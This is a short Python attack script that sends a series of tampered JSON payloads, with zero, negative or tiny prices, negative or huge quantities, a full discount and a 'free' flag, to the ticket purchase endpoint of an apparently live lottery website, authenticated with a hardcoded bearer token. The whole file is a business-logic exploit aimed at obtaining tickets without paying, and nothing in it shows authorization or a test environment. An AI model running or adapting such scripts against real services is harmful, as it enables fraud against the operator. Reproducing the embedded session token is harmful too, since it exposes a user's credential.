#!/usr/bin/env python3
"""
Try to buy a ticket with a manipulated price or quantity
"""
import requests

TOKEN  = "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VySWQiOjk3NDMsIm9wZXJhdG9ySWQiOjEsInNpZCI6ImMyNzU1ODUwZmExNjNmNDU4NjdjNmVhZDBmMjcyOTJlZGFiNTk1NjVjNmE4NjE1YWU3NGUwZjFkNDdjMjhiNjMiLCJpYXQiOjE3NzQzNzIwMTYsImV4cCI6MTc3Njk2NDAxNn0.fB7NOUJ8ynDdLi7WYyOX7EjpqFa_hCsqBTLxUZgUxFo"
URL    = "https://play.ilotto.co.zw/api/v1/tickets/purchase"
HEADERS = {
    "Authorization": f"Bearer {TOKEN}",
    "X-Requested-With": "XMLHttpRequest",
    "User-Agent": "Mozilla/5.0",
    "Content-Type": "application/json"
}

payloads = [
    {"game_id": 1, "quantity": 1, "price": 0},          # zero price
    {"game_id": 1, "quantity": 1, "price": -1},         # negative price
    {"game_id": 1, "quantity": -1, "price": 5.00},      # negative quantity
    {"game_id": 1, "quantity": 9999, "price": 5.00},    # overflow quantity
    {"game_id": 1, "quantity": 1, "price": 0.001},      # penny price
    {"game_id": 1, "quantity": 1, "discount": 100},     # 100% discount
    {"game_id": 1, "quantity": 1, "is_free": True},     # free flag
]

print(f"[*] Testing {len(payloads)} payloads on {URL}...")
for p in payloads:
    try:
        r = requests.post(URL, json=p, headers=HEADERS, timeout=5)
        print(f"Payload {p} -> HTTP {r.status_code}: {r.text[:120]}")
    except Exception as e:
        print(f"[-] Error testing payload {p}: {e}")
